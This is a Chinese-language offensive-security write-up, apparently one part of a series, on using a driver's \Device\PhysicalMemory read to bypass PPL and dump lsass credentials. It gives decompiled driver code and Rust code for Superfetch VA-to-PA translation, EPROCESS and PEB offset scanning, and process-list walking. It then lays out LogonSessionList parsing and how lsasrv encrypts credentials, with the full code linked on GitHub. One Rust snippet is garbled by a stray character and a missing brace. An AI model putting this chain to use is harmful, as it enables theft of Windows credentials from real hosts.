140005285            OBJECT_ATTRIBUTES ObjectAttributes = struct OBJECT_ATTRIBUTES {
140005285                .Length = 0x30
140005285                .RootDirectory = 0
140005285                .Attributes = 0
140005285                .ObjectName = &DestinationString
140005285                .SecurityDescriptor = 0
140005285                .SecurityQualityOfService = 0
140005285            }
14000529b            HANDLE var_60
14000529b            NTSTATUS rax_1 =
14000529b                ZwOpenSection(SectionHandle: &var_60, DesiredAccess: 4, &ObjectAttributes)
1400052a1            rbx = rax_1
1400052a1
1400052a5            if (rax_1 s>= STATUS_SUCCESS)
1400052f2                NTSTATUS rax_3 = ZwMapViewOfSection(SectionHandle: var_60,
1400052f2                    ProcessHandle: -ffffffffffffffff, &BaseAddress, ZeroBits: 0,
1400052f2                    CommitSize: arg_10, &SectionOffset, ViewSize: &arg_10,
1400052f2                    InheritDisposition: ViewUnmap, AllocationType: 0, Win32Protect: 2)
1400052f8                rbx = rax_3
1400052fa                NTSTATUS arg_20 = rax_3
1400052fa
140005303                if (rax_3 s>= STATUS_SUCCESS)
14000530d                    int64_t BaseAddress_1 = BaseAddress
140005318                    sub_140001040(arg3, BaseAddress_1, arg_10)
140005349                    ZwUnmapViewOfSection(ProcessHandle: -ffffffffffffffff,
140005349                        BaseAddress: BaseAddress_1)
140005349
140005354                ZwClose(Handle: var_60)
140005354
14000536d        return zx.q(rbx)
```

很多老驱动下读取物理内存的途径就是通过访问\Device\PhysicalMemory在PTE中建立映射之后得到可读物理页进行物理内存读取的。\Device\PhysicalMemory这个内核对象是一种特殊的Section对象，我们就对比普通的PE文件的Section，每一个PE文件的Section背后都是映射的一部分代码、数据等内容，但是这个Section映射的是整个物理内存，所以在我们拿到这个\Device\PhysicalMemory的句柄之后能够直接通过偏移获取到任意物理内存。早期Rootkit由于用户态也能够直接通过NtOpenSection映射获取到这个Section，所以常用他作为任意物理读取一个入口。

聊的稍微远了一点，抓一下重点，理清参数之后看逻辑怎么走 ：

`if (arg3 == 0 || (0xfff & arg1) != 0 || (0xfff & arg2) != 0`这里就是做参数校验，一般使用也不会超出限制，直接看else中的内容

```c
NTSTATUS rax_1 = ZwOpenSection(SectionHandle: &var_60, DesiredAccess: 4, &ObjectAttributes)
```

这一段之前的逻辑是常规的内核态下通过代码访问内核对象，以及它自己本身属于内核态下访问Section句柄常用API，我们直接看之后的获取\Device\PhysicalMemory到内核句柄之后怎么走的ZwMapViewOfSection以及最后的读取逻辑

```c
1400052a5            if (rax_1 s>= STATUS_SUCCESS)
1400052f2                NTSTATUS rax_3 = ZwMapViewOfSection(SectionHandle: var_60,
1400052f2                    ProcessHandle: -ffffffffffffffff, &BaseAddress, ZeroBits: 0,
1400052f2                    CommitSize: arg_10, &SectionOffset, ViewSize: &arg_10,
1400052f2                    InheritDisposition: ViewUnmap, AllocationType: 0, Win32Protect: 2)
1400052f8                rbx = rax_3
1400052fa                NTSTATUS arg_20 = rax_3
1400052fa
140005303                if (rax_3 s>= STATUS_SUCCESS)
14000530d                    int64_t BaseAddress_1 = BaseAddress
140005318                    sub_140001040(arg3, BaseAddress_1, arg_10)
140005349                    ZwUnmapViewOfSection(ProcessHandle: -ffffffffffffffff,
140005349                        BaseAddress: BaseAddress_1)
140005349
140005354                ZwClose(Handle: var_60)
```

&BaseAddress起始为0，SectionOffset是用户传入的初始偏移地址，arg_10是要读取的长度，那最后拿到的就是从指定初始偏移处读取指定长度之后的内存

如果映射成功，此时&BaseAddress会得到成功创建PTE之后的起始虚拟地址，那此后就需要从他这里开始进行读取即可，继续请出我们之前分析IRP_MJ_DEVICE_CONTROL的时候理清的函数：sub_140001040，那个时候的调用语境为`sub_140001040(arg2->AssociatedIrp.MasterIrp, data_140003028, zx.q(rax_2))` 第一个参数作为最终返回值（Systembuffer），第二个参数是读取地址的基地址，第三个参数是要读取的长度

整理起来就是从BaseAddress_1开始读取arg_10长度的内容，存入到Systembuffer中，那之后Systembuffer会作为返回值返回到用户态

至此，一个完整的物理内存读的利用就梳理完毕了，但是现在有个问题，我怎么知道指定进程的物理地址？如果之前有学习过保护模式的师傅应该还能够记得一些相关的内容：

如此庞大的索引查找机制如果时时刻刻都按照既定的路线进行地址查找的话肯定会存在速度上的损失。所以windows基于CPU以及PFN这两方向分别做了相应的缓存机制，CPU级别是通过MMU硬件逻辑实现一层Translation Lookaside Buffer. TLB缓存

PFN是看各自的操作系统实现的一种数据库，以物理页框号（PFN）为下标，记录每一个 4 KB 物理页框当前处于什么状态（空闲、活动、待机、已修改/脏、被换出等）、引用计数是多少、归属哪个进程/页面文件、**以及对应的虚拟地址**等信息。

类似的缓存机制有很多，但实际上用户态下通过代码就能够借助PFN数据库直接实现VA->PA的转化，下面参考superfetch通过获取物理页的PFN中的元数据反向建表获取其对应的虚拟地址

### Superfetch VA->PA

最开始的项目应该是<https://github.com/jonomango/superfetch> ，本次我们采用Rust形式做实现，参考的是这位师傅写的Rust库

<https://github.com/I3r1h0n/SuperFetch>

实现的关键代码，完整代码会在最后的代码实现中整体展示如下：

main.rs

```rust
pub mod geteprocess;

use std::{env,io, process::ExitCode};
use superfetch::MemoryMap;
use geteprocess::{get_process_handle_info_VA};

fn run_va_to_pa() -> Result<(), String> {
    println!("Enter a hexadecimal VA to look up in a fresh Superfetch snapshot:");

//接收用户输入
    let mut input = String::new();
    io::stdin()
        .read_line(&mut input)
        .map_err(|e| e.to_string())?;
    let value = input.trim();
    let digits = value
        .strip_prefix("0x")
        .or_else(|| value.strip_prefix("0X"))
        .unwrap_or(value);
    let va = usize::from_str_radix(digits, 16).map_err(|_| "Invalid hexadecimal VA")?;

    // superfetch uses winapi's c_void, which is distinct from std::ffi::c_void.
	// 获取PFN数据库数据、构建VA-PA对照表查找
    let address = va as *mut winapi::ctypes::c_void;
    let map = unsafe { MemoryMap::snapshot() }.map_err(|e| format!("Snapshot failed: {e}"))?;
    let pa = map
        .translate(address)
        .map_err(|e| format!("Lookup failed for {va:#x}: {e}"))?;
    println!("VA {va:#x} -> snapshot PA {pa:#x} (process ownership unverified)");
    Ok(())
}

fn run_pid_to_va(pid: u32) -> Result<(), String> {
    let vas = get_process_handle_info_VA(pid)?;
    println!("[+] PID {pid} matched {} handle entries:", vas.len());
    if vas.is_empty() {
        return Err("未找到本进程中对应的进程句柄；目标可能已退出，或句柄信息查询未匹配".into());
    }

    println!("[+] Taking a Superfetch snapshot to translate the object VAs...");
    let map = unsafe { MemoryMap::snapshot() }
        .map_err(|e| format!("Superfetch snapshot failed: {e}"))?;
    for (idx, va) in vas.iter().enumerate() {
        let object_va = *va as usize;
        match map.translate(*va as *mut winapi::ctypes::c_void) {
            Ok(pa) => println!("    [{idx}] EPROCESS object VA: {object_va:#x} -> snapshot PA {pa:#x}"),
            Err(e) => println!("    [{idx}] EPROCESS object VA: {object_va:#x}; not present in this snapshot ({e})"),
        }
    }
    Ok(())
}
```

geteprocess.rs

```rust
use std::ffi::c_void;
use std::slice;
pub type NTSTATUS = i32;
pub const STATUS_SUCCESS: NTSTATUS = 0;
pub const STATUS_INFO_LENGTH_MISMATCH: NTSTATUS = 0xC0000004u32 as i32;

pub fn query_handle_information() -> Result<Vec<u8>, String> {
    let mut buf_size: usize = 0x100000; // 初始 1 MB，系统句柄较多时通常较大
    let mut buf = vec![0u8; buf_size];

	//NtQuerySystemInformation拿到的句柄表有很多，这里每一次获取都是瞬时快照需要loop调节缓冲大小
    loop {
        let mut ret_len: u32 = 0;
        let status = unsafe {
            NtQuerySystemInformation(
                SYSTEM_HANDLE_INFORMATION,
                buf.as_mut_ptr() as *mut c_void,
                buf_size as u32,
                &mut ret_len,
            )
        };

        if status >= STATUS_SUCCESS {
            if (ret_len as usize) <= buf.len() {
                buf.truncate(ret_len as usize);
            }
            return Ok(buf);
        }

        if status != STATUS_INFO_LENGTH_MISMATCH {
            return Err(format!("NtQuerySystemInformation 失败, NTSTATUS: {:#x}", status));
        }

        let next_size = if (ret_len as usize) > buf_size {
            (ret_len as usize).saturating_mul(2)
        } else {
            buf_size.saturating_mul(2)
        };
        let Ok(next_u32) = u32::try_from(next_size) else {
            return Err("缓冲区大小超出 u32 上限".into());
        };
        buf_size = next_u32 as usize;
        buf.resize(buf_size, 0);
    }
}
pub fn get_process_handle_info_VA(pid: u32) -> Result<Vec<*mut c_void>, String> {
    //句柄表获取到VA是TargetHandle的EPROCES-VA，这里打开一下目标进程的句柄，此时句柄表中就会有本次调用的Entry，之后定位当前进程PID+Handle值
    let h_process = unsafe { OpenProcess(PROCESS_QUERY_LIMITED_INFORMATION, 0, pid) };
    if h_process.is_null() {
        return Err(format!("OpenProcess 失败, pid={pid}"));
    }
    let cur_pid = unsafe { GetCurrentProcessId() } as u16;
    let h_val = (h_process as usize) as u16;
    let raw = query_handle_information()?;
    let header_offset = size_of::<u64>();
    let entry_size = size_of::<SystemHandleTableEntryInfo>();
    if raw.len() < header_offset + size_of::<u32>() {
        return Err("返回缓冲区长度不足".into());
    }
    let total_handles = unsafe { *(raw.as_ptr() as *const u32) } as usize;
    let max_entries = (raw.len() - header_offset) / entry_size;
    let count = total_handles.min(max_entries);
    let mut vas = Vec::new();
    unsafe {
        let entries_ptr = raw.as_ptr().add(header_offset) as *const SystemHandleTableEntryInfo;
        for i in 0..count {
            let entry = &*entries_ptr.add(i);
            if entry.unique_process_id == cur_pid && entry.handle_value == h_val {
                vas.push(entry.object);
            }
        }
    }
    Ok(vas)

}
```

这两段源码能够直接编译使用，抓住主线：

> NtQuerySystemInformation 获取句柄表快照，通过当前程序pid+TargetProcess进程（其实随便都可以，只要不是本身就有PPL防护）定位有效进程对象EPROCESS VA
>
> superfetech 建立快照映射表，VA传入转化PA ，这一步superfetch需要sedebug权限，存在限制

使用效果如下：

![image](./images/07.webp)

1780是我自己开的计算器，这里其实只要能够定位到一个内核进程对象的VA都可以，因为反正是需要通过遍历KPROCESS的ActiveProcessLinks定位到指定进程（本次实验是lsass）的EPROCESS。

这里稍微看一下ActiveProcessLinks的作用

![image](./images/08.webp)

在EPROCESS中它的偏移值是随着版本变化而变化的，所以拿到物理地址之后找固定偏移其实是不够通用的，这里我们回忆EPROCESS的结构体

```c
struct _EPROCESS
{
    struct _KPROCESS Pcb;                                                   //0x0
    struct _EX_PUSH_LOCK ProcessLock;                                       //0x1c8
    VOID* UniqueProcessId;                                                  //0x1d0
    struct _LIST_ENTRY ActiveProcessLinks;                                  //0x1d8
    struct _EX_RUNDOWN_REF RundownProtect;                                  //0x1e8
    union
    {
        ULONG Flags2;                                                       //0x1f0
        struct
。。。。。

}
}
```

UniqueProcessId在我们获取EPROCESS的VA时候也能够确定，因为就是指定的进程PID，且如果是X64的地址按8位对齐，所以一旦定位到UniqueProcessId，往后8字节就能够大概率定位到ActiveProcessLinks，拿到之后就可以开始逐步遍历内核对象链表。初步的实现思路就是这些。

# 代码实现

代码实现的内容依旧是只会多不会少。原理分析部分最后只是讲了初步思路，接下来梳理一下整体的实现思路

首先是第一个部分，我要先完成定位lsass进程EPROCESS以及PEB的工作，为后续的解析lsass内存做铺垫，整体逻辑图如下：

![image](./images/09.webp)

感受了流程之后接下来一步一步实现

## 获取内核态进程EPROCESS快照

先是通过`NtQuerySystemInformation`获取到当前全局表快照，这一步需要SeDebugPrivilege权限实在是没办法，要么就是在攻击链路中找一个新的漏洞打到管理员之后再打这个，要么就只能够另辟蹊径完全不同的一条路，这里就仅作有条件情况下的演示：

```rust
pub fn query_handle_information() -> Result<Vec<u8>, String> {
    let mut buf_size: usize = 0x100000; // 初始 1 MB，系统句柄较多时通常较大
    let mut buf = vec![0u8; buf_size];

//NtQuerySystemInformation获取到的具体句柄快照大小不确定，这里loop只是为了优化buffer大小
    loop {
        let mut ret_len: u32 = 0;
        let status = unsafe {
            NtQuerySystemInformation(
                SYSTEM_HANDLE_INFORMATION,
                buf.as_mut_ptr() as *mut c_void,  //接收参数
                buf_size as u32,
                &mut ret_len,
            )
        };

		//如果获取成功就返回loop，此时buf存储的就是句柄表快照
        if status >= STATUS_SUCCESS {
            if (ret_len as usize) <= buf.len() {
                buf.truncate(ret_len as usize);
            }
            return Ok(buf);
        }

        if status != STATUS_INFO_LENGTH_MISMATCH {
            return Err(format!("NtQuerySystemInformation 失败, NTSTATUS: {:#x}", status));
        }

        let next_size = if (ret_len as usize) > buf_size {
            (ret_len as usize).saturating_mul(2)
        } else {
            buf_size.saturating_mul(2)
        };
        let Ok(next_u32) = u32::try_from(next_size) else {
            return Err("缓冲区大小超出 u32 上限".into());
        };
        buf_size = next_u32 as usize;
        buf.resize(buf_size, 0);
    }
}
```

获取快照之后接下来就是定位一个有效EPROCESSVA，可以指定pid=4或者其他有效进程即可（甚至本进程PID都行），因为反正是要遍历双向链表定位目标进程EPROCESS

```c
pub fn get_process_handle_info_VA(pid: u32) -> Result<Vec<*mut c_void>, String> {
    //句柄表获取到VA是TargetHandle的EPROCESS-VA，这里打开一下目标进程的句柄，此时句柄表中就会有本次调用的Entry，之后定位当前进程PID+Handle值
    let h_process = unsafe { OpenProcess(PROCESS_QUERY_LIMITED_INFORMATION, 0, pid) };
    if h_process.is_null() {
        return Err(format!("OpenProcess 失败, pid={pid}"));
    }

    let cur_pid = unsafe { GetCurrentProcessId() } as u16;
    let h_val = (h_process as usize) as u16;
    let raw = query_handle_information()?;
    let header_offset = size_of::<u64>();
    let entry_size = size_of::<SystemHandleTableEntryInfo>();
    if raw.len() < header_offset + size_of::<u32>() {
        return Err("返回缓冲区长度不足".into());
    }
    let total_handles = unsafe { *(raw.as_ptr() as *const u32) } as usize;
    let max_entries = (raw.len() - header_offset) / entry_size;
    let count = total_handles.min(max_entries);
    let mut vas = Vec::new();
    unsafe {
        let entries_ptr = raw.as_ptr().add(header_offset) as *const SystemHandleTableEntryInfo;
        for i in 0..count {
            let entry = &*entries_ptr.add(i);
            if entry.unique_process_id == cur_pid && entry.handle_value == h_val {
                vas.push(entry.object);
            }
        }
    }
    Ok(vas)
}
```

此时我们拥有了一个EPROCESS的VA，又由于获取的时候是结合PID进行判断的，我们可以通过先获取当前EPROCESS的PA，然后去读取一定量的内存值，在进行扫描和匹配PID所对应的物理区间和地址，记录其偏移，又根据uniqueProcessID之后紧跟就是ActiveProcessLinks双向链表，进一步定位链表的偏移。

## EPROCESS结构偏移扫描

这一步要考虑到不同windows版本下的EPROCESS存在不同的偏移值，现在我们拿到的只是一个有效的EPROCESSVA和PA,真正需要的是指定目标进程的EPROCESS中的一些值，比如PEB信息。

在没有看endlesspandorabox师傅实现之前我还想着内置不同版本的偏移组进行一一比对，在代码实现篇章的最开始我已提到，当我们获取EPROCESS的PA之后，可以通过驱动物理内存读取先读一部分内存，然后开始扫描内存中UniqueProcessId PID肯定是好定位的，step为8的进行取值和判定即可，当定位到UniqueProcessId之后便可以直接step+取出ActiveProcessLinks指针

```c
struct _EPROCESS
{
    struct _KPROCESS Pcb;                                                   //0x0
    struct _EX_PUSH_LOCK ProcessLock;                                       //0x1c8
    VOID* UniqueProcessId;                                                  //0x1d0
    struct _LIST_ENTRY ActiveProcessLinks;                                  //0x1d8
    struct _EX_RUNDOWN_REF RundownProtect;                                  //0x1e8
    union
    {
	}
。。。。
```

实现如下：

```rust
pub fn scan_eprocess_offsets_in_buffer(
    buf: &[u8],
    pid: u32,
    eprocess_va: Option<usize>,
    expected_image_name: Option<&str>,
) -> Vec<EprocessOffsets> {
    let min_win = PTR_SIZE * 3;
    if buf.len() < min_win {
        return Vec::new();
    }

    (0..=buf.len() - min_win)
        .step_by(PTR_SIZE)
        .filter_map(|off| {
            if read_ptr_at(buf, off)? != pid as u64 {
                return None;
            }
            let links_off = off + PTR_SIZE;
            let flink = read_ptr_at(buf, links_off)?;
            let blink = read_ptr_at(buf, links_off + PTR_SIZE)?;
            if !is_kernel_pointer(flink) || !is_kernel_pointer(blink) {
                return None;
            }
            if let Some(base) = eprocess_va {
                let self_va = base.wrapping_add(links_off) as u64;
                if flink == self_va || blink == self_va {
                    return None;吧
            }
            let image_file_name = expected_image_name.and_then(|name| {
                let max = buf.len().checked_sub(IMAGE_FILE_NAME_LEN)?;
                find_offset_hinted(links_off + PTR_SIZE * 2, max, 1, |i| {
                    matches_image_name(&buf[i..i + IMAGE_FILE_NAME_LEN], name, true)
                })
            });
            Some(EprocessOffsets {
                unique_process_id: off,
                active_process_links: links_off,
                image_file_name,
                peb: None,
                flink,
                blink,
                list_verified: false,
            })
        })
        .collect()
}
```

此时我们拿到了样例EPROCESS结构体的偏移以及ActiveProcessLinks的具体值，实际上我们还可以通过扫描当前自己EPROCESS的fileimagename定位相应的offset，下一步遍历双向链表的时候就可以直接通过这个已知的offset直接定位值是否为想要的进程名（这里imagefilename的值最多15位，然后最后一位一定是\0要注意，超过14位会截断）

根据以上思路，我们还可以直接一次性把PEB的偏移也算出来，PEB的具体值是一个用户态下的虚拟地址，所以值理论是`0x0000_0000_0000_0000 ~ 0x0000_7FFF_FFFF_FFFF`这个区间，在扫描EPROCESS内存的时候只要是符合这个区间的值我们都记录成待选，然后一个一个将其VA转PA，继续接着读内存进行扫描，这一点扫描也是根据PEB中开头的结构偏移基本不变，比如的Ldr以及ImageBaseAddress,两者偏移是0x18以及0x10，Ldr中存储的值作为VA也应该符合之前的区间，ImageBaseAddress存的就是之前进程的VA也能够比较硬的进行最终确认，实现如下：

```rust
pub fn scan_peb_offset_in_buffer_with(
    buf: &[u8],
    search_start: usize,
    translate_va: &impl Fn(usize) -> Result<u64, String>,
    read_pa: &impl Fn(u64, usize) -> Result<Vec<u8>, String>,
) -> Option<usize> {
    let max = buf.len().checked_sub(PTR_SIZE)?;
    let (im_off, ldr_off) = if PTR_SIZE == 8 { (0x10, 0x18) } else { (0x08, 0x0C) };

    find_offset_hinted(search_start, max, PTR_SIZE, |off| {
        let Some(val) = read_ptr_at(buf, off).filter(|&v| is_user_address(v)) else {
            return false;
        };
        let Ok(peb_pa) = usize::try_from(val).map_err(|_| String::new()).and_then(translate_va) else {
            return false;
        };
        let Ok(hdr) = read_pa(peb_pa, PEB_HEADER_PROBE_SIZE) else {
            return false;
        };
        let (Some(im), Some(ldr)) = (read_ptr_at(&hdr, im_off), read_ptr_at(&hdr, ldr_off)) else {
            return false;
        };
        is_user_address(im) && is_user_address(ldr) && im != val && ldr != val
    })
}
```

至此我们已经拥有了下面这些关键性偏移记录

```rust
pub struct EprocessOffsets {
    pub unique_process_id: usize,
    pub active_process_links: usize,
    pub image_file_name: Option<usize>,
    pub peb: Option<usize>,
    pub flink: u64,
    pub blink: u64,
    pub list_verified: bool,
}
```

现在就可以开始根据active_process_links进行双向链表遍历，定位到指定PID的进程EPROCESS并根据记录的偏移进行内存读取

那直接就拿lsass.exe进程举例

## lsass内存读取与解析

### lsass服务解析

Local Security Authority，平时打域打的师傅应该对其不陌生，从minikatz各种解密和dump的手法开始衍生出很多相关的免杀绕过手法，就为了提取出里面的凭据内容。我们从微软的官方安全文档中也能够管中窥豹看他的作用：

<https://learn.microsoft.com/zh-cn/windows-server/security/windows-authentication/credentials-processes-in-windows-authentication#windows-credentials-authentication-overview>

![image](./images/10.webp)

这么看其实很难理解lsass在windows认证体系中的作用，我们举一个最简单的例子

假设 `CONTOSO\stoocea`​ 登录桌面，然后打开记事本和 PowerShell，windows打开pc的时候是不是首先会弹出winlogon的GUI窗口供我们输入密码？此时UI部分接收到密码之后会通过LPC的方式和LSA中的服务进行通信，之后LSA服务会根据不同的请求认证类型去调用不同认证服务的接口完成不同的认证，比如我们当前这个账号`CONTOSO\stoocea`是域账号，那么他会通过kerbneros服务与DC通信完成通信认证之后返回结果，如果是本地用户认证，那么会通过NTLM服务与本地SAM服务进行通信认证。

认证的流程不是我们这里关注的重点，我们只需要直到登录成功之后，LSA会做什么？这里依旧是看具体的例子，还是看本地通过SAM认证的形式：

具体和本地SAM进行通信的是MSV1_0认证包，在完成本地认证之后，MSV自己是不会存储凭据对照之类的缓存，MSV对应的实现msv1_0.dll本质是lsass的导入dll，所以即使MSV自己有缓存也算是lsass.exe进程的缓存，在登陆之后会做如下操作：

- `lsasrv.dll`​ 会为这次交互式登录分配一个 64 位的本地唯一标识符 **​`LUID`​**​ **（Logon ID）** ，作为整套内存结构的核心索引键，随后在全局的 **​`LogonSessionList`​**（登录会话链表）中插入一个会话节点，这个会话节点存储的信息结构遵循：

  - **会话骨架：** 记录用户名、主机名/域名、用户 SID、登录类型、认证包 ID 等基础信息。
  - **挂载的主凭据块：** `msv1_0.dll`​ 校验成功后，会把派生出的用户凭据（主要是 **NT Hash**，以及策略允许时的 LM Hash、SHA1 摘要等）打包返回给 `lsasrv.dll`​。`lsasrv.dll`​ 使用 `LsaProtectMemory`​ 将其加密为 **Primary Credentials（主凭据）** 结构体，直接挂载到该 `LUID`​ 节点下的凭据链中（节点上会标记该凭据归属 `MSV1_0` 包）。

### LogonSessionList存储解析

LogonSessionList在现代windows中存储结构是一个分桶表，其实本质上是LogonSessionList + LogonSessionListCount的双层结构

![image](./images/11.webp)

此时当我们取得Buckets[X]任意一个双向链表的头—`LSAP_LOGON_SESSION`结构体，他的具体结构体属性如下：

- Flink / Blink (双向循环指针)
- LogonId (64位 LUID 主键)
- UserName / LogonDomain / pSid
- LogonType / Session / LogonTime
- ReferenceCount (引用计数)
- Credentials (二级链表指针) （如果你是Kerberos这种纯网络登录记录的Logonsession这里Credetnials指针会为NULL）

此时再深入Credentials链表指针解引用得到的结构体定义如下：

- Next (下一认证包节点)
- AuthenticationPackageId (如 MSV1_0)
- PrimaryCredentials (三级链表指针)

为什么这里还会存在一级指针呢？注意此时记录的单位是logonsession，在windows中一个session是能够同时使用、认证多个服务的，所以只有进入到单个Session中才能够一窥具体的凭据值

继续深入`PrimaryCredentials`指针解引用：

- Next (下一凭据项)
- LogonDomainName (域名)
- Primary (标签 “Primary”)
- Credentials (长度与密文缓冲区指针)

Credentials 中就是具体的凭据值和相应服务属性、解密后结构、扩展字段

- 加密形态：lsasrv.dll 对称密钥加密
- 解密后结构：MSV1_0_PRIMARY_CREDENTIAL
- 核心内容：NT Hash (16字节)、SHA1 / 可选 LM Hash
- 扩展字段：DPAPI 相关派生数据

至此我们一层层往下解引用之后，来到具体的凭据段Credentials.Buffer,如果此时存在内存读取的功能就能够直接拿到凭据了，但如果开启了Credential Guard(VBS)的话，最后Credentials会变成：

- 加密形态：VTL 1 隔离加密存根 (Stub)
- 托管进程：lsaiso.exe (Credential Guard)
- 常规内存状态：域账户无可用明文 NT Hash
- 解包方式：仅限安全内核代理调用

不过本文并不讲这种情况，在后续的文章中我会对其进行分析。绕开他之后，接下来我们就已经拿到了Credentials具体的加密值，如何解密呢？

### Credentials 加解密

一句话概括就是：

> `lsasrv.dll`​ 在系统启动时会借助 Windows CNG 在内存中随机生成一套对称密钥与初始向量（IV），随后根据凭据缓冲区的字节长度是否按 8 字节对齐，在 **3DES-CBC** 与 **AES-128-CFB** 两种算法之间自动分流完成原地加密；解密的本质，则是沿着同一进程堆内的 CNG 句柄链还原原始对称密钥，再按相同的长度分流规则逆向解密。

每次系统重启的时候SESSION0初始化lsass.exe的时候 `lsasrv.dll`​ 会调用内部函数 **​`LsaInitializeProtectedMemory`​**​，通过随机数接口（`BCryptGenRandom`）在内存中生成三组关键密码学材料（每次重启都会重新随机生成，绝不落盘），其具体值和全局名称如下：

| **全局符号（位于 lsasrv.dll .data 段）** | **长度 / 形态** | **算法与工作模式** | **关键细节** |
| --- | --- | --- | --- |
| **​`InitializationVector`​** | 16 字节原始字节数组 | 公共初始向量（IV） | 直接以明文数组存放在全局数据段中；3DES 取其前 8 字节，AES 取全部 16 字节。 |
| **​`h3DesKey`​** | `BCRYPT_KEY_HANDLE`指针 | **3DES**​（24 字节密钥，**CBC**模式） | 块大小为 8 字节，用于加密长度是 8 字节整数倍的缓冲区。 |
| **​`hAesKey`​** | `BCRYPT_KEY_HANDLE`指针 | **AES-128**​（16 字节密钥，**CFB**模式） | 借由 CFB 模式将分组密码转为流式加密，可处理任意非对齐长度。 |

初始化完成之后等待SSPI完成认证向LSA返回凭据时，lsasrv会调用LsaProtectMemory进行加密

`LsaProtectMemory`具体执行三步

- **拷贝临时 IV：** 把全局 `InitializationVector`​ 复制到当前线程的局部栈缓冲区。因为 CBC/CFB 链式加密会在运算过程中原地改写传入的 IV，必须先拷贝副本，确保全局 `InitializationVector` 保持不变以供后续所有会话复用。
- **按长度对 8 取模分流（核心设计）：**​`LsaProtectMemory`​ 要求​**原地加密（In-Place）** ，不能扩大调用方传入的堆内存长度，因此不能添加填充字节（Padding）。微软为此采用了双算法分流策略：

  - 当 `BufferSize % 8 == 0`​（8 字节对齐）：调用 `BCryptEncrypt`​，使用 **​`h3DesKey`​**​ **（3DES-CBC）** 和临时 IV 的​**前 8 字节**。
  - 当 `BufferSize % 8 != 0`​（非 8 字节对齐）：调用 `BCryptEncrypt`​，使用 **​`hAesKey`​**​ **（AES-128-CFB）** 和临时 IV 的​**全部 16 字节**。
- **原地覆写密文：** 加密完成后，密文直接覆写回原始 `Buffer`​ 地址并挂在 `LogonSessionList` 的第三级凭据节点下。

> 注：以上双算法分流是 Windows Vista 至 Windows 10 及主流 Windows 11 版本中 `lsasrv.dll` 的经典实现；在较新的 Windows 11 24H2 与 Server 2025 演进中，微软正逐步淘汰 3DES 并向纯 AES 与 VBS 隔离路径迁移。

解密的时候会通过LsaUnprotectMemory函数进行解密

- 同样先复制一份全局 `InitializationVector` 副本。
- 同样检查 `BufferSize % 8`​，决定调用 `BCryptDecrypt`​ 配合 `h3DesKey`​（3DES-CBC）还是 `hAesKey`（AES-128-CFB）。
- 在内存中短暂解密出明文哈希完成计算后，立即重新加密或清零临时副本。

所以实际上正常解密流就已经提供了相应的思路，现在的关键点是获取到密钥，然后逆推之前的加密结果属于哪种加密方式，最后进行解密，这一部分就参考mimikatz了，因为内容实在过多，所以最终的实现代码我就存放至github，包括之前的物理内存读取+ EPROCESS解析与偏移记录等等

<https://github.com/Stoocea/PPL-bypass-example>

‍

# 后日谈

整体完结对于我自己来说是有点虎头蛇尾，主要是要补充的知识太多，我想全部讲清楚，但是发现想要讲清楚的每一个部分都需要大量笔墨去带，导致中后端比较臃肿，且在最后对于lsass解析的部分太过草率了，但如果要加上的话就实在是太多了，字数都来到了12000字左右，所以有讲的不清晰或者有看不懂的地方师傅们可以直接找我交流。

‍

‍

# Ref

<https://blog.endlessparadox.com/posts/202607/%E6%BB%A5%E7%94%A8%E5%90%88%E6%B3%95%E9%A9%B1%E5%8A%A8%E7%9A%84%E8%89%BA%E6%9C%AF/>

<https://www.vergiliusproject.com/kernels/x64/windows-11>

<https://gemini.google.com/>

<https://learn.microsoft.com/en-us/windows-server/security/windows-authentication/credentials-processes-in-windows-authentication>
